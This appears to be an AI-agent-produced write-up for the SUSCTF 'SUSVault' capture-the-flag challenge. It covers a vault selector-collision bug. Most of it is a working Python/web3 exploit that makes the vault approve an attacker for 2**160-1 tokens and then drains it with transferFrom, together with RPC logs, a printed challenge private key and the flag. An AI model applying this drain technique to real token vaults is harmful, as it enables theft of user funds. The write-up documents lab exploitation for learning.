- `exp\seusus-ctf\chal\9\274-SUSVault\SUSVault_attachment.zip`（13,608 B，`5482620018be811a86e0742469669a4332dae2b39414085dfc0ad5845736b299`）、`题面.md`（149 B，`8daef153dccd5a23b1a397b7f6c46bdc0cfa03cc0aa1cb4ed61315a6bc7e8934`）
- 台账：`exp\seusus-ctf\274-SUSVault\flag-ledger.md`（1,877 B，`d1bbedc6cc7b3cf1378818a53ec8be2e13351d261f0aa933310212d23773f5ef`）、`challenge-board.md`（2,706 B，`e90458107e39d513d8d33019417290cc351a4dde9ec2186ad9f3586b41b9c777`）、`evidence-index.md`（7,687 B，`7d466ae8b746d5a59a4a60eec441ba185312cb101291b11f1050a6d95faab881`）、工作区根 `flag-ledger.md`（13,859 B，`56ccc40278fc6dceff00bacd1da4b91694724aee6adf438a00d594e61ba48b59`，`extract_flag.py` 的来源② 就是它）
- `exp\seusus-ctf\274-SUSVault\mock_artifacts\`（**假容器隔离区**）：`README.md`（741 B，`bb0edebfbea8cec4077c3e2ecad24fd3f06a5e94b6ea4b380cd87fbcdcdd5e5f`）、`FLAG.txt`（32 B，内容 `SUSCTF{mock_container_flow_ok}` = **占位假 flag**，`79114bb567104ba58673495198a72b5867895f744e7a198cf89cab23d364cd18`）、`mock_fullloop.log`（17,464 B，`a0f1ee1aa2ca6ea0cfeeb16947b18ee049cd2f50d417a092d9c1cc86cbe74040`）、`rehearsal_containerflow.log`（6,796 B，`19a7794a101fe19563170c33617367e72d6125b82753921ff2f81040c846ffab`）、`container_dump.json`（578 B，`0728f5a0b1c9eb865664e2ed73b53d792739dba1d091fbe1a7f0e7d762a39725`）
- 工具面（本次实际用到、核过存在）：`D:\AI\dsh\ctf-venv\Scripts\python.exe`（255,200 B，web3 8.0.0 + eth-account + py-evm/eth-tester/py-solc-x 本次现装）、`exp\mcp-browser\wsrx-lite.mjs`（2,086 B）、`exp\mcp-browser\seusus-http.mjs`（2,512 B）、`exp\seusus-ctf\273-SUSBank\bin\foundry\anvil.exe`（46,431,744 B）/ `cast.exe`（68,344,832 B，anvil 1.8.5 / cast 1.8.5）
- **源记录未保留**（源记录提到但工作区已无对应独立文件，本节不列为证据）：`sel_check.py` 的完整 stdout（只剩 `evidence-index.md` 里那一行逐字片段）；`solve_direct.py` 的完整 stdout 未单独落盘（真机回显以 `container_rpc.log` 与同路径的 `rerun.log` 为准）；源 WP 提到的 `probe_after_solve.txt`/`probe_*.txt` 属 mock 容器产物，已随 `mock_artifacts/` 隔离，**不得当真机证据**

## 有效路线

一句话链路：`sel_check.py 把 5 个 check_* 的选择器与 ERC20 求交 → 全部命中且 approve 是杀招 → account 填 token 自己的地址（不写账户合约）→ register(token, player, 2**160-1, 0) 让金库亲自 approve 出自己的 2**160-1 额度 → transferFrom(vault, player, 100e18) 一次清空 → 判据 token.balanceOf(vault)==0 成立 → GET /flag 出旗`。

## 失败与调整

- `register(token, player, uint256.max, 0)` → `execution reverted: b''`（**无 reason**）、`status=0 gasUsed=24600`；看 gas 像「一进函数就炸」，第一反应会去怀疑「token 上根本没有那些 check 函数」
  ⇒ 调整：分两步排掉 —— ① `mock_bisect.py` 用低级 call 把 5 个选择器逐条打到 token 上，全 `ok=1`（`approve` 回 `…0001`）⇒ callee 侧无责；② `diag.py` 只变 `param2` 做对照（`0x0` → `status=1 gasUsed=65910`；`MAX` → `status=0 gasUsed=24600`）⇒ 定位到**入口 ABI 解码**：`param2` 声明是 `address`，solc 校验高 96 位为 0。改成 `2**160-1` 后 `local_verify.log` 立刻 PASS。
- 想按题面「让自定义账户持资」**真写一个账户合约**（`MiniAccount.sol` 末尾 `// your function...` 的诱导），把 5 个 check 老老实实实现一遍
  ⇒ 调整：发现 5 个选择器全是 ERC20、account 填 token 地址就能全过，自写账户对拿钱**毫无帮助**，直接放弃写合约（该方向已进死路库）。
- 真机沿用本地假设、先按 Setup 包装器探针（`Setup.vault()`）
  ⇒ 现象：`eth_call` `0xfbfa77cf` 回 `{"code": 3, "message": "execution reverted", "data": "0x"}`（`container_rpc.log:42`）。调整：改用 `token()`(0xfc0c546a) 判型确认 target 就是 SUSVault 本体，写 `solve_direct.py` **跳过 Setup 探针**，直接对 target 打两笔。
- `local_verify.py` 里的「EOA 当 account」负向对照报出**意外成功**
  ⇒ 复查发现**判据写错了**：eth-tester 对 `status=0` 不抛异常，当时没查 `status` 就把"没报错"当成了通过。调整：该条**当场作废并更正**（不算结论），负向事实改由 `mock_bisect.log` 的 `register(token) status=0 gas=24600` 提供 —— 教训是**判据本身也要被验证**。
- `extract_flag.py` 第一版正则把结尾 `}` 漏在捕获组外（写成 `[^}`]+` 再接 `\}`），于是两份来源比对报「不一致」
  ⇒ 调整：把 `}` 包进捕获组，并把比对从「看起来一样」升级为 **byte 级** `f1 == f2`（结果 `byte-identical : True`）；结论：兜底校验必须逐字节，正则自身也得被校验。
- 本地假容器彩排回显里带着占位假 flag `SUSCTF{mock_container_flow_ok}`，与真机 84 字符 flag 形状相似，极易误当真 flag
  ⇒ 调整：把全部 mock 产物移进 `mock_artifacts/` 并写 `README.md` 标注；真容器证据**只认** `container_rpc.log` / `FLAG.txt` / `flag_verify.log` / `decode_real_tx.log`。
- 直接打平台 API 想自己开容器：`GET /api/game/9/challenge/274/instance` → **HTTP 403 `permission denied`**
  ⇒ 调整：按队内纪律，平台 API 归主控，容器开槽与真机抓包由主控执行；本线只读题面与 `env`（`env` 可读，回 `{"name":"susvault","tag":"ret.sh.cn/shadowed:latest","port":8080,"app_protocol":"http","internet":false}`）。

## 结果及验证方法

- **结果**：`susctf{h0W-@6oUT-tR@N5FEr(ADdrE5s,u1ntZ56)_and-w0rKmyDlrEFulowner(uint256,uint256)0}`（**84 字符**）
- **验证 ①（真机执行回显，第一现场）**：`exp\seusus-ctf\274-SUSVault\container_rpc.log` 第 223–225 行 → `### GET /flag` / `RES 200 {"solved": true, "flag": "susctf{h0W-@6oUT-tR@N5FEr(ADdrE5s,u1ntZ56)_and-w0rKmyDlrEFulowner(uint256,uint256)0}"}`。
- **验证 ②（双来源逐字对撞 = 独立复算，非人工转录）**：`python extract_flag.py` → `flag_verify.log`：`来源① container_rpc.log` 与 `来源② 工作区 flag-ledger` 两行 repr 相同、`len : 84`、`solved : True`、`byte-identical : True`，脚本据此写出 `FLAG.txt`。84 这个长度同时被 `extract_flag.py` 的 `len(f1)` 与 `FLAG.txt` 的落盘尺寸各自算了一遍。
- **验证 ③（链上 receipt 铁证，不靠接口自报）**：TX1 `0xd78d79a1…38c7` 收据 `status: "0x1"` + `topics[0] = 0x8c5be1e5…b925`（Approval）、`data = 0x…ffffffffffffffffffffffffffffffffffffffff`；独立 `eth_call allowance(vault, player)` 回同一值 `1461501637330902918203684832716283019655932542975` = 2**160-1。TX2 `0xb84a2aa5…ade4` 收据 `status: "0x1"` + `topics[0] = 0xddf252ad…b3ef`（Transfer）、`data = 0x…056bc75e2d63100000`（100e18）；事后 `balanceOf(vault)` → `0x0`、`balanceOf(player)` → `0x…056bc75e2d63100000`。
- **验证 ④（第二套独立 EVM + 第三方工具）**：foundry anvil 1.8.5（chainId 31337）上重打一遍（`anvil_rehearsal.log`：TX1 `674bab59…` / TX2 `25aa5caa…` 均 `status=1`），并用 `cast` 直读链上状态：`isSolved()(bool)` → `true`、`balanceOf(vault)` → `0`。
- **验证 ⑤（本地两路独立复现）**：`local_verify.log` → `[+] LOCAL VERIFY: PASS`（py-evm/eth-tester，`allowance = 2**160-1`、vault 归零、`isSolved = True`）；`verify_prod_path.log` → `[+] PROD-PATH VERIFY: PASS`（**真实签名裸交易**路径，现场新造 EOA，tx `64dbc58d…`/`7f483b03…`）⇒ 不是模拟器特权路径的假阳性。
- **字节级核验（长度）**：`FLAG.txt` 文件 size = **85 B**，`flag_verify.log` 打印 `len : 84` ⇒ **84 字符 + 1 个 `\n`**，两边自洽；`susctf{` 起、`}` 收。
- **字节级核验（hexdump 片段）**：`FLAG.txt` `Get-Content -Raw | Format-Hex` 前 16 字节 `73 75 73 63 74 66 7B 68 30 57 2D 40 36 6F 55 54` = `susctf{h0W-@6oUT`；末字节 `7D` = `}`（第 0x50 行 `36 29 30 7D 0A` = `6)0}` + LF）。
- **题面自印证**：flag 明文本身就是提示 —— `tR@N5FEr(ADdrE5s,u1ntZ56)`（`transfer(address,uint256)`）与 `owner(uint256,uint256)` 都是函数签名形态，正对「选择器碰撞」这个考点；真机 TX2 的 selector `0x23b872dd` = `transferFrom(address,address,uint256)`。
- **平台回显**：主控提交后到账 **589 分**（`flag-ledger.md` 记「已解（平台到账）」、`challenge-board.md` 同记）—— 此项为主控转述，非本线实测。

## exp

主脚本 `exp\seusus-ctf\274-SUSVault\solve_direct.py`（真机一键：读 `/instance` → 需要就 `POST /environment/start` → 两笔交易 → `GET /flag`；**逐字来自真实文件**，仅按要求在顶部补一行保存路径注释）：

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 保存路径: exp/seusus-ctf/274-SUSVault/solve_direct.py（依赖同目录 exploit.py：sig/w/ALLOW/send_raw_tx/ERC20_ABI/VAULT_ABI）
"""274 SUSVault —— 直连容器版（跳过 exploit.py 里会 revert 的 Setup 探针）

容器真值：/instance 返回的 target_address 就是 SUSVault 本体（有 token() 没有 vault()），
所以不走「Setup -> vault()」那条路，直接：
  TX1  vault.register(token, player, 2**160-1, 0)   → 金库亲自 token.approve(player, 2**160-1)
  TX2  token.transferFrom(vault, player, bal)        → 金库清零
  GET  /flag                                         → flag
"""
import json
import sys
import time
import urllib.error
import urllib.request

from web3 import Web3

sys.path.insert(0, r"D:\AI\deepseek harness\dsh666\exp\seusus-ctf\274-SUSVault")
import exploit as EX  # noqa: E402

BASE = "http://127.0.0.1:18080"


def http(path, method="GET", body=None, timeout=40):
    data = json.dumps(body).encode() if body is not None else None
    headers = {"Accept": "application/json"}
    if data:
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(BASE + path, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:
        return 0, str(e).encode()


def main():
    st, b = http("/instance")
    info = json.loads(b)
    if info.get("state") != "running":
        print(f"[!] state={info.get('state')}，先 POST /environment/start")
        http("/environment/start", "POST", {})
        for _ in range(60):
            time.sleep(2)
            st, b = http("/instance")
            info = json.loads(b)
            if info.get("state") == "running":
                break
            print("   waiting...", info.get("state"))
    inst = info["instance"]
    rpc = BASE + inst["rpc_path"]
    vault_addr = inst["target_address"]
    token_addr = inst["token_address"]
    player = inst["player_address"]
    pk = inst["player_private_key"]
    print(f"[*] rpc      = {rpc}")
    print(f"[*] vault    = {vault_addr}")
    print(f"[*] token    = {token_addr}")
    print(f"[*] player   = {player}")

    w3 = Web3(Web3.HTTPProvider(rpc, request_kwargs={"timeout": 40}))
    print(f"[*] chainId={w3.eth.chain_id} block={w3.eth.block_number}")
    acct = w3.eth.account.from_key(pk)
    print(f"[*] acct from pk = {acct.address}")
    print(f"[*] player ETH   = {w3.from_wei(w3.eth.get_balance(Web3.to_checksum_address(player)), 'ether')}")

    token = w3.eth.contract(address=Web3.to_checksum_address(token_addr), abi=EX.ERC20_ABI)
    vault = w3.eth.contract(address=Web3.to_checksum_address(vault_addr), abi=EX.VAULT_ABI)

    print(f"[*] vault.token()          = {vault.functions.token().call()}")
    print(f"[*] vault.balanceOf(vault) = {vault.functions.balanceOf(vault_addr).call()}")
    print(f"[*] vault.balanceOf(me)    = {vault.functions.balanceOf(player).call()}")
    print(f"[*] isRegistered(token)    = {vault.functions.isRegistered(token_addr).call()}")
    print(f"[*] token.balanceOf(vault) = {token.functions.balanceOf(vault_addr).call()}")
    print(f"[*] token.balanceOf(me)    = {token.functions.balanceOf(player).call()}")

    # ---- TX1: register ----
    data1 = (EX.sig("register(address,uint256,address,uint256)")
             + EX.w(token_addr) + EX.w(player) + EX.w(EX.ALLOW) + EX.w(0))
    EX.send_raw_tx(w3, acct, vault_addr, data1, label="register(token)")
    print(f"[*] allowance(vault -> me) = {token.functions.allowance(vault_addr, player).call()}")

    # ---- TX2: drain ----
    bal = token.functions.balanceOf(vault_addr).call()
    print(f"[*] vault token balance    = {bal}")
    data2 = (EX.sig("transferFrom(address,address,uint256)")
             + EX.w(vault_addr) + EX.w(player) + EX.w(bal))
    EX.send_raw_tx(w3, acct, token_addr, data2, label="drain")

    print(f"[*] after: vault token bal = {token.functions.balanceOf(vault_addr).call()}")
    print(f"[*] after: my token bal    = {token.functions.balanceOf(player).call()}")

    # ---- flag ----
    for i in range(6):
        st, b = http("/flag")
        txt = b.decode("utf-8", "replace")
        print(f"[*] GET /flag -> HTTP {st}  {txt[:300]}")
        if st == 200:
            try:
                j = json.loads(txt)
                if j.get("flag"):
                    print("\n[+] FLAG = " + j["flag"])
                    return 0
            except Exception:
                pass
        time.sleep(2)
    return 1


if __name__ == "__main__":
    sys.exit(main())
```

它 import 的 `exploit.py`（15,573 B，sha256 `dc1a0a80377ac6ab1a219bd1ccbf02d99fb5404ce4deb1432d570c4f065a9900`）里被用到的 5 个符号，逐字摘录（该文件第 49-50、74-81、201-216 行）：

```python
ALLOW = (1 << 160) - 1          # param2 是 address 类型 -> 上限 2**160-1
ETHER = 10 ** 18

def sig(s):
    return keccak(text=s)[:4]

def w(x):
    if isinstance(x, str):
        x = int(x, 16)
    return int(x).to_bytes(32, "big")

def send_raw_tx(w3, acct, to, data, label="", gas=800000):
    nonce = w3.eth.get_transaction_count(acct.address)
    try:
        gas = max(gas, int(w3.eth.estimate_gas({"from": acct.address, "to": to, "data": data}) * 1.5))
    except Exception:
        pass
    tx = {"from": acct.address, "to": Web3.to_checksum_address(to), "data": data,
          "nonce": nonce, "chainId": w3.eth.chain_id, "gas": gas, **_fee(w3)}
    signed = acct.sign_transaction(tx)
    raw = getattr(signed, "raw_transaction", None) or signed.rawTransaction
    h = w3.eth.send_raw_transaction(raw)
    rc = w3.eth.wait_for_transaction_receipt(h, timeout=180)
    log(f"[+] {label:22s} tx={h.hex()} status={rc.status} gasUsed={rc.gasUsed}")
    if rc.status != 1:
        raise RuntimeError(f"{label} reverted (status=0)")
    return rc
```

运行输出（真机；抄自 `rerun.log` 与 `container_rpc.log`，其中 `{…}` / `…` 为长行省略、`REQ/RES` 的 JSON 外壳省略，**判据字段逐字**）：

```text
# ① 真机探测（rerun.log 逐字）
[*] GET /instance -> HTTP 200
    {"state": "running", "instance": {"rpc_path": "/rpc/ue_q6uAU06PrjxBmDch-CoD0UG2MLLEA", "target_address": "0x96B6Bf20b676D3Ef542D92d59b2671E24f817444", "token_address": "0x5731F09924164D2a566Cc252A69F93AFEBc0A063", "player_address": "0xB69a33A6BBAA4ae567693B9fbEDE62516e309637", "player_private_key": "0x8a7be5fd0128d0754f2b8c09868cc55ee8cb44768b5caa89eea3f580a6f7ff74"}}
[*] rpc=http://127.0.0.1:18080/rpc/ue_q6uAU06PrjxBmDch-CoD0UG2MLLEA
[*] target(setup)=0x96B6Bf20b676D3Ef542D92d59b2671E24f817444      ← 实为 SUSVault 本体
[*] token=0x5731F09924164D2a566Cc252A69F93AFEBc0A063
[*] player=0xB69a33A6BBAA4ae567693B9fbEDE62516e309637
[*] chainId=31338 block=1 player_eth=0.01

# ② 起手余额（container_rpc.log:173-174，判据字段逐字）
REQ eth_call {"to": "0x5731F09924164D2a566Cc252A69F93AFEBc0A063", "data": "0x70a0823100000000000000000000000096b6bf20b676d3ef542d92d59b2671e24f817444"}
RES 0x0000000000000000000000000000000000000000000000056bc75e2d63100000        ← 100e18 全在金库

# ③ TX1 register → 金库亲自 approve（container_rpc.log:156-165，判据字段逐字）
RES 200 {"jsonrpc": "2.0", "id": 28, "result": "0xd78d79a1291effcee8dfbdd83a40f938a61bbb3da4e0e8ed017dbe4e746138c7"}
RES 200 {"jsonrpc": "2.0", "id": 29, "result": {"type": "0x2", "status": "0x1", "cumulativeGasUsed": "0x14565", "logs": [{… "topics": ["0x8c5be1e5ebec7d5bd14f71427d1e84f3dd0314c0f7b2291e5b200ac8c7c3b925", "0x00000000000000000000000096b6bf20b676d3ef542d92d59b2671e24f817444", "0x000000000000000000000000b69a33a6bbaa4ae567693b9fbede62516e309637"], "data": "0x000000000000000000000000ffffffffffffffffffffffffffffffffffffffff" …}]}}
REQ eth_call {"to": "0x5731F09924164D2a566Cc252A69F93AFEBc0A063", "data": "0xdd62ed3e…96b6bf20…b69a33a6…"}       ← allowance(vault, player)
RES 0x000000000000000000000000ffffffffffffffffffffffffffffffffffffffff         ← 2**160-1 = 1461501637330902918203684832716283019655932542975

# ④ TX2 transferFrom → 金库清零（container_rpc.log:200-219，判据字段逐字）
RES 200 {"jsonrpc": "2.0", "id": 43, "result": "0xb84a2aa50042ddc27ae9623f89f3d5777187e7c4f4b6b3005dee0f95e93aade4"}
RES 200 {"jsonrpc": "2.0", "id": 44, "result": {"type": "0x2", "status": "0x1", "cumulativeGasUsed": "0xce85", "logs": [{… "topics": ["0xddf252ad1be2c89b69c2b068fc378daa952ba7f163c4a11628f55a4df523b3ef", "0x00000000000000000000000096b6bf20b676d3ef542d92d59b2671e24f817444", "0x000000000000000000000000b69a33a6bbaa4ae567693b9fbede62516e309637"], "data": "0x0000000000000000000000000000000000000000000000056bc75e2d63100000" …}]}}
RES 200 {"jsonrpc": "2.0", "id": 46, "result": "0x0000000000000000000000000000000000000000000000000000000000000000"}   ← balanceOf(vault) = 0
RES 200 {"jsonrpc": "2.0", "id": 49, "result": "0x0000000000000000000000000000000000000000000000056bc75e2d63100000"}   ← balanceOf(player) = 100e18

# ⑤ 出旗（container_rpc.log:223-225 逐字）
### GET /flag
RES 200 {"solved": true, "flag": "susctf{h0W-@6oUT-tR@N5FEr(ADdrE5s,u1ntZ56)_and-w0rKmyDlrEFulowner(uint256,uint256)0}"}

# ⑥ flag 双来源 byte 级核验（flag_verify.log 的判据字段逐字；该日志的中文标签以 GBK 落盘显示为乱码，值/长度/布尔逐字）
来源① container_rpc.log  : 'susctf{h0W-@6oUT-tR@N5FEr(ADdrE5s,u1ntZ56)_and-w0rKmyDlrEFulowner(uint256,uint256)0}'
            len          : 84
            solved       : True
来源② 工作区 flag-ledger : 'susctf{h0W-@6oUT-tR@N5FEr(ADdrE5s,u1ntZ56)_and-w0rKmyDlrEFulowner(uint256,uint256)0}'
byte-identical           : True
[+] 已写 FLAG.txt（逐字，无改动）
[+] FLAG = susctf{h0W-@6oUT-tR@N5FEr(ADdrE5s,u1ntZ56)_and-w0rKmyDlrEFulowner(uint256,uint256)0}
```

本地两路复现的实际回显（可脱离容器重跑；**节选逐字**抄自 `local_verify.log` / `verify_prod_path.log`，省略处为地址行与 `…` 截断）：

```text
# local_verify.py → local_verify.log
[+] compiled Setup, bytecode 13572 bytes
[*] vault SUS = 100.0 ether ; isSolved=False
[*] TX1 register(token) status=1 gas=86050
[+] allowance[vault][attacker] = 1461501637330902918203684832716283019655932542975  (2**160-1=1461501637330902918203684832716283019655932542975)
[*] vault SUS after = 0
[*] attacker SUS    = 100.0 ether
[*] isSolved        = True
[+] LOCAL VERIFY: PASS

# verify_prod_path.py → verify_prod_path.log
[*] TX1 calldata = 0x81f5fe7b…4f9da333…8c1bc39c…0000ffffffffffffffffffffffffffffffffffffffff…0000
[+] register(token)        tx=64dbc58d67ba248689a5cacd1c08e57113cd4a7452c794f38574c19f6eaec426 status=1 gasUsed=86050
[+] allowance[vault][player] = 1461501637330902918203684832716283019655932542975
[+] drain vault            tx=7f483b03143a9f15323a8bece2498480329c178308d9da5f82ebedf7435dbaef status=1 gasUsed=53626
[*] isSolved (after)    = True
[+] PROD-PATH VERIFY: PASS
```

## 最终 Flag

```text
susctf{h0W-@6oUT-tR@N5FEr(ADdrE5s,u1ntZ56)_and-w0rKmyDlrEFulowner(uint256,uint256)0}
```
